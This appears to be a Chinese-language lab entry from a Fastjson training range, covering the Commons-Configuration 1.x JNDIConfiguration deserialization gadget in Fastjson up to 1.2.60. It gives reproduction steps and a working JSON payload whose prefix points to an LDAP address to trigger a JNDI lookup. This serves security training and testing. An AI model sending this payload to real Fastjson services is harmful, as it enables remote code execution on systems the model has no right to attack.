---
id: v160-commons-config-jndi
title: Commons-Configuration 1.x JNDIConfiguration (<=1.2.60)
category: FastJSON 1.2.60~1.2.67 特定链
navLabel: 1.2.60 JNDIConfiguration
navOrder: 12
learnOrder: 20
difficulty: 入门
affected: 原始场景
scenario: v160-commons-config-jndi
businessEndpoint: /api/parse
businessField: prefs
summary: 文档中对应 Fastjson <=1.2.60。需要 commons-configuration 1.10 且开启 AutoType。prefix 指向 LDAP/RMI 地址后会触发 JNDI 查询。
source: 1.0.0
versions: 1.2.60~1.2.62
---

# Commons-Configuration 1.x JNDIConfiguration (<=1.2.60)

## 概述
文档中对应 Fastjson <=1.2.60。需要 commons-configuration 1.10 且开启 AutoType。prefix 指向 LDAP/RMI 地址后会触发 JNDI 查询。

## 场景信息
- 版本：<=1.2.60
- 依赖：commons-configuration:1.10
- 方式：JNDI

## 复现步骤
1. 阅读上方原理与场景信息；
2. 在右侧业务场景或专家模式（/api/parse）发送下方 Payload；
3. 观察验证面板（业务响应 / 产物 / beacon / 命令输出）。

## Payload（原始场景）
```json
{
  "@type": "org.apache.commons.configuration.JNDIConfiguration",
  "prefix": "ldap://127.0.0.1:1389/Exploit"
}
```

## 说明
本篇由 1.0.0 原项目场景「Commons-Configuration 1.x JNDIConfiguration (<=1.2.60)」全量导入，保证知识条目完整；详细链级跟踪可在后续版本继续深化。

## 来源
- FastJSON 靶场 1.0.0 场景：`v160-commons-config-jndi`
- 默认端点：`/api/parse`
